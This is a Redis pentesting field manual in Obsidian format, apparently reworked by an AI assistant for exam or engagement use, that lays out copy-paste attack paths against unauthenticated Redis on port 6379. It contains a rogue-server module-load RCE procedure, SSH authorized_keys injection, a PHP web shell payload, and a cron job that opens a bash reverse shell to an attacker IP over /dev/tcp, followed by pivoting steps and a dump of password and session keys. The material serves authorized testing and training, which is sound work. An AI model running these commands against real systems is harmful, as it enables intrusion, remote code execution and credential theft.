---


---

# Redis Pentesting Field Manual — TCP/6379
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ ENUM_HUB]]

> [!TLDR] Mission Control
> Redis is an in-memory data store (default TCP/6379). Unauthenticated access is a critical finding. 
> **Primary Goal**: Gain RCE via Module Loading (Redis 4.x–5.0.5), or fallback to File Write (SSH/Cron/Webshell).
> **Workflow**: Enumerate Version/Auth → Check Write Permissions → Execute Prioritized Exploit → Collect Proof → Cleanup.

> [!CHECK] Enumeration Checklist
- [ ] **Connect & Auth Check**: Run `redis-cli -h 172.16.5.25` then `INFO`. If it returns data without `-a`, it is unauthenticated (Critical).
- [ ] **Version Check**: Note `redis_version` (e.g., `4.0.9` is highly vulnerable to Module RCE).
- [ ] **OS & User Context**: Note `os` (e.g., `Linux 4.15.0`) to infer the running user (often `redis`, `ubuntu`, or `root`).
- [ ] **Directory Enumeration**: Run `CONFIG GET dir` and `CONFIG GET dbfilename` to identify the current working directory and default dump file.
- [ ] **Keyspace Check**: Run `INFO keyspace`. An empty keyspace (`db0:keys=0`) is ideal for clean file-write payloads.
- [ ] **Module Check**: Run `MODULE LIST` to verify if module loading is currently enabled or restricted.

---

 >[!DANGER] Exploitation Paths (Prioritized)

### Path 1: Redis Module Load RCE (Redis 4.0 – 5.0.5)
> [!ATTENTION] This is the gold standard for Redis 4.x. It loads a malicious `.so` file to register a custom OS-execution command (e.g., `system.exec`).
1. Clone and compile the exploit module on your attack machine.
2. Use the exploit script to connect, load the module, and spawn a shell.

> [!EXAMPLE] Module RCE Execution
> ```bash
> # 1. On Attack Machine: Clone and compile
> git clone https://github.com/n0b0dyCN/redis-rogue-server.git
> cd redis-rogue-server && make
> 
> # 2. Start listener
> nc -lvnp 4444
> 
> # 3. Execute exploit (provides interactive shell or reverse shell)
> python3 redis-rogue-server.py --rhost 172.16.5.25 --lhost 172.16.5.200
> ```

### Path 2: SSH Authorized Keys Injection
> [!WARNING] Requires knowing the Redis user's home directory (e.g., `/var/lib/redis` or `/home/redis`). Fails if the `.ssh` directory doesn't exist or has strict permissions.
1. Generate an SSH key pair.
2. Format the public key with surrounding newlines (`\n\n`) to survive Redis serialization.
3. Write it to the target's `authorized_keys` file via Redis `SAVE`.

> [!EXAMPLE] SSH Key Injection
> ```bash
> # 1. Generate and format key
> ssh-keygen -t rsa -f redis_key -N ""
> (echo -e "\n\n"; cat redis_key.pub; echo -e "\n\n") > formatted_key.txt
> 
> # 2. Push to Redis
> cat formatted_key.txt | redis-cli -h 172.16.5.25 -x set crackit
> 
> # 3. Redirect save path and execute
> redis-cli -h 172.16.5.25
> > CONFIG SET dir /var/lib/redis/.ssh/
> > CONFIG SET dbfilename authorized_keys
> > SAVE
> 
> # 4. Connect
> ssh -i redis_key redis@172.16.5.25
> ```

### Path 3: Cronjob or Web Shell Injection
> [!QUESTION] Fallback if Paths 1 & 2 fail. Requires identifying a writable web root (e.g., `/var/www/html`) or cron directory via `CONFIG GET dir`.
- **Web Shell**: Set `dir` to `/var/www/html` and `dbfilename` to `shell.php`. Payload: `SET test "<?php system($_GET['c']); ?>"`
- **Cronjob**: Set `dir` to `/var/spool/cron/crontabs/` and `dbfilename` to `root`. Payload: Bash reverse shell wrapped in `\n\n`.

> [!EXAMPLE] Cronjob Injection
> ```bash
> # 1. Push payload with newlines
> echo -e "\n\n* * * * * /bin/bash -c 'bash -i >& /dev/tcp/172.16.5.200/4444 0>&1'\n\n" | redis-cli -h 172.16.5.25 -x set payload
> 
> # 2. Redirect save path and execute
> redis-cli -h 172.16.5.25
> > CONFIG SET dir /var/spool/cron/crontabs/
> > CONFIG SET dbfilename root
> > SAVE
> ```

---

> [!SUCCESS] Post-Exploitation & Pivoting
- [ ] **Stabilize Shell**: Upgrade to a fully interactive TTY (`python3 -c 'import pty; pty.spawn("/bin/bash")'`).
- [ ] **Enumerate Internal Network**: Check `ip a`, `cat /etc/hosts`, and `netstat -antp` for other internal services (e.g., MySQL, internal web apps).
- [ ] **Check Redis Replication**: Run `INFO replication`. If `role:slave`, note the `master_host` for lateral movement.
- [ ] **Dump Sensitive Data**: If RCE fails but access remains, dump keys: `KEYS *password*`, `KEYS *session*`, `GET <key>`.

---

> [!DONE] Proof Collection & Cleanup
- [ ] **Capture Proof**: Take screenshots of `INFO`, `whoami`, `id`, and the final flag.
- [ ] **Restore Configuration**: If you altered `dir` or `dbfilename`, revert them immediately to prevent service disruption.
> [!EXAMPLE] Cleanup Commands
> ```text
> CONFIG SET dir /var/lib/redis
> CONFIG SET dbfilename dump.rdb
> FLUSHDB  # Only if authorized and necessary to remove your payload key
> ```
- [ ] **Document**: Record the exact exploit path, version, and commands used for the final report.

---

> [!WARNING] Operational Cautions
> - `KEYS *` may block Redis on large keyspaces; use `SCAN 0` for safer iteration.
> - `SAVE`, `CONFIG SET`, and file writes can disrupt production services. Use only in authorized labs/engagements.
> - Always verify the target's Redis version before attempting Module RCE, as it will fail on 3.x or patched 5.x+ instances.


> [!SUCCESS] What Changed & Why
1. **Prioritized Exploitation**: Grouped attacks into "Path 1, 2, 3" so you know exactly what to try first based on the version (like your `4.0.9` target).
2. **Actionable Checklists**: Replaced dense paragraphs with `- [ ]` checkboxes for rapid, step-by-step execution during an exam or engagement.
3. **Cleaned Up Examples**: Removed redundant or overly complex scripts (like the massive Python brute forcer) and kept only the high-yield, copy-paste-ready commands.
4. **Strict Callout Usage**: Applied your preferred `[!TLDR]`, `[!CHECK]`, `[!DANGER]`, `[!ATTENTION]`, `[!WARNING]`, `[!EXAMPLE]`, `[!QUESTION]`, `[!SUCCESS]`, and `[!DONE]` format consistently for rapid visual scanning in Obsidian.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ ENUM_HUB]]  ·  Manual home → [[README]]

